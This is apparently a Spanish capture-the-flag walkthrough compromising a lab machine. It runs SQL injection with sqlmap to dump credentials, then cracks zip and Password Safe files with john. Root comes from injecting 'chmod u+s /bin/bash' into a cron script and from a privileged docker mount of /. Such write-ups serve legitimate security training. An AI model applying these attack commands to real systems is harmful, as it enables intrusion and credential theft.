<img width="819" alt="image" src="https://github.com/user-attachments/assets/00399ccd-d2fd-442c-b71d-f52d62a52c97" />


Empezamos con un **nmap -p- --open -sS -sC -sV --min-rate 2000 -n -vvv -Pn 192.168.1.173** y descubrimos 


<img width="443" alt="image" src="https://github.com/user-attachments/assets/8d5e209a-3c06-4a19-a8ae-0eaa6d3042fb" />


vemos lo que nos aparece en la **url**


<img width="930" alt="image" src="https://github.com/user-attachments/assets/1599aafc-e94d-4913-89ea-5eff42517e6b" />


Realizamos un **gobuster dir -u http://192.168.1.173 -w /usr/share/wordlists/dirbuster/directory-list-2.3-medium.txt -x php,html,txt,zip**


<img width="359" alt="image" src="https://github.com/user-attachments/assets/7bc15901-e613-4309-abab-4393f07402e4" />


Analizamos todas las páginas que nos descubre gobuster pero no encontramos nada, así que vamos probando en las **url** que acaban en **php** si alguna tiene algún posible **sql injection** descubriendo que funciona en la **http://192.168.1.173/post.php?id=1**


<img width="770" alt="image" src="https://github.com/user-attachments/assets/6bd102cc-36f5-459b-b16c-c88cf0339209" />

Realizamos un **sqlmap -u http://192.168.1.173/post.php?id=1 --forms --batch -dbs** y descubrimos las siguientes bases de datos.



<img width="398" alt="image" src="https://github.com/user-attachments/assets/3bc2d82a-c0f7-4e73-b0a2-531f1b24abf6" />


Ahora entraremos en la **blog** a ver que descubrimos, **sqlmap -u http://192.168.1.173/post.php?id=1 --forms -D blog --tables -batch**


<img width="458" alt="image" src="https://github.com/user-attachments/assets/8298a152-38d3-425a-a6f3-34140d389f8a" />


Ahora descubrimos las columnas de la base de datos **Blog** y de la tabla **user**, **sqlmap -u http://192.168.1.173/post.php?id=1 --forms -D blog -T users --columns -batch**



<img width="427" alt="image" src="https://github.com/user-attachments/assets/92621299-cdb6-47d2-b3a7-fa923df75703" />



Ahora descubrimos el contenido de las columnas, **password** y **username**, **sqlmap -u http://192.168.1.173/post.php?id=1 --forms -D blog -T users -C username,password --dump**



<img width="437" alt="image" src="https://github.com/user-attachments/assets/ea58e3ea-fab4-4d54-866d-c5bc8e6a5c29" />



Como vemos, tenemos descifrado el usuario **david**, con lo que aprovecharemos para entrar por **ssh** , tras probar el puerto 22 no funciona así que aprovechamos el puerto 2222 por ello usamos el comando **ssh david@192.168.1.173 -p 2222**



<img width="413" alt="image" src="https://github.com/user-attachments/assets/4167f928-e076-4f1d-9ab4-fbf626045fbd" />



Tras acceder e investigar un poco la máquina victima descubrimos en el **home/david** una carpeta que es **.hidden**


<img width="334" alt="image" src="https://github.com/user-attachments/assets/534ebb42-0b7b-4dac-8440-d95d3c9eb6f2" />


Como observamos tenemos un archivo **zip**, que no podemos descomprimir. 


<img width="206" alt="image" src="https://github.com/user-attachments/assets/fca6ecab-2570-4eae-912b-ded26ac677af" />


Lo que haremos pasarnos el archivo **credenciales.zip** a nuestra máquina para este cometido desde kali ejecutaremos el siguiente comando
**scp david@192.168.1.174:/home/david/.hidden/credenciales.zip ./home/kali**


<img width="463" alt="image" src="https://github.com/user-attachments/assets/bfeccc0c-dda9-46f6-aec7-85c58e131be9" />



Ahora que tenemos nuestro archivo, usaremos **zip2john credenciales.zip > hash**



<img width="472" alt="image" src="https://github.com/user-attachments/assets/7b08e407-0416-4f3d-95d1-45ea099a7d2c" />


ahora usaremos **john hash -w=/usr/share/wordlists/rockyou.txt**


<img width="386" alt="image" src="https://github.com/user-attachments/assets/d9f9de98-f53c-4a30-af3c-bd67a037c2d8" />


Ahora lo descomprimimos con **unzip credenciales.zip**, nos facilita un archivo que se llama **credenciales.xlsx** que al abrirlo vemos las password



<img width="617" alt="image" src="https://github.com/user-attachments/assets/16987b08-3bbf-46f8-8199-56fa178b8fd3" />


ya tenemos la **Pass** de **maria** asi que nos logeamos



<img width="221" alt="image" src="https://github.com/user-attachments/assets/e1686f59-955c-401c-8702-b88abffa55f3" />



Tras revisar con el usuario de maria encontramos un archivo **backup.sh** que suponemos que se ejecutará cada cierto tiempo, pero revisando los procesos activos de maria no vemos ese proceso así que pruebo con el script de **PSPY64**, donde vemos que se ejecuta cada minuto



<img width="419" alt="image" src="https://github.com/user-attachments/assets/dac574be-013a-45ff-bfc3-9cd2d9e09801" />
<img width="343" alt="image" src="https://github.com/user-attachments/assets/a5ad1ddc-8956-42d4-8720-ed917fdde227" />`


ahora modificaremos el archivo **backup.sh** para ello usaremos el comando **echo "chmod u+s /bin/bash**, pasado un minuto le daremos **bash -p**



<img width="418" alt="image" src="https://github.com/user-attachments/assets/d581f389-c0c1-4f46-bf6c-b63f38dbfbb0" />
<img width="433" alt="image" src="https://github.com/user-attachments/assets/7749a6d2-b03f-4dd6-9afe-07ba12ead56b" />


ya somos root ahora revisamos la ruta **ROOT** y vemos un archivo llamado **TODO_LIST.txt**


<img width="127" alt="image" src="https://github.com/user-attachments/assets/2ee2062d-19f6-4f94-80f4-3d57c78572b1" />

donde vemos un mensaje que nos llama la atencion tanto el usuario **IAN y la contraseña**


<img width="475" alt="image" src="https://github.com/user-attachments/assets/a1611b36-d2a0-493a-9b11-100d9d2ece8d" />



Así que me abro otra terminal y pruebo conectarme con el usuario **IAN** con la contraseña **IANBATMAN** y vemos que funciona



<img width="368" alt="image" src="https://github.com/user-attachments/assets/fceccee5-2fa2-464f-acd8-a43715f6f7af" />


Donde encontramos la bandera de usuario


<img width="259" alt="image" src="https://github.com/user-attachments/assets/3f0fe136-12e2-4969-a651-ab121589d2b0" />



Revisando el equipo victima encuentro en **/home** el usuario **elliot**


<img width="239" alt="image" src="https://github.com/user-attachments/assets/2686edbb-c4e8-4a75-9474-2650a6527189" />



y dentro de su usuario la siguiente carpeta


<img width="208" alt="image" src="https://github.com/user-attachments/assets/8c350d79-7ebe-497e-a74d-866bba67f21c" />


tras intentar abrirlas me da error, asi que me lo llevo a mi kali a ver si puedo abrirlo con un script **scp ian@192.168.1.174/home/elliot/miscredenciales.psafe3  /home** 


<img width="476" alt="image" src="https://github.com/user-attachments/assets/00cc5025-5956-4c0b-bb17-5a0670e393a6" />



Ahora uso **pwsafe2john miscredenciales.psafe3 > hash**


<img width="476" alt="image" src="https://github.com/user-attachments/assets/33fec7ca-f42a-4588-a786-ddb12a3ae36c" />


Ahora usaremos **john hash -w=/usr/share/wordlists/rockyou.txt**



<img width="392" alt="image" src="https://github.com/user-attachments/assets/b916af0c-b8e3-472a-b889-d284846547b0" />



Nos instalamos el programa **pwsafe**, y lo usamos de la siguiente manera **pwsafe miscredenciales.psafe3**



<img width="259" alt="image" src="https://github.com/user-attachments/assets/3e726a07-a4c6-46ec-8910-446cea4d03c3" />


ahora ya tenemos el usuario y la pass de **elliot** nos logeamos


<img width="245" alt="image" src="https://github.com/user-attachments/assets/9c7c54d0-62ed-442a-b880-2a541aa3bc02" />


**su elliot**


<img width="306" alt="image" src="https://github.com/user-attachments/assets/82e78051-d713-4937-993f-3092fd9a924c" />


Como observamos no tenemos privilegios para *sudo -l** pero si pertenece al grupo docker lo que nos lleva a la explotación por ese permiso de grupo


<img width="458" alt="image" src="https://github.com/user-attachments/assets/d32dc8f1-3f3b-4eec-b439-588019dc5df1" />


usamos el siguiente comando y ya somos root **docker run -it --rm --privileged -v /:/mnt debian**


<img width="370" alt="image" src="https://github.com/user-attachments/assets/122d544e-b1d2-4aea-9c42-e34dea6898fd" />


Nos dirijimos a **mnt** y a **root** y encontramos la **flag de root**


<img width="299" alt="image" src="https://github.com/user-attachments/assets/9d93acb3-a24a-445e-8c10-6ce5239f34c2" />
 


























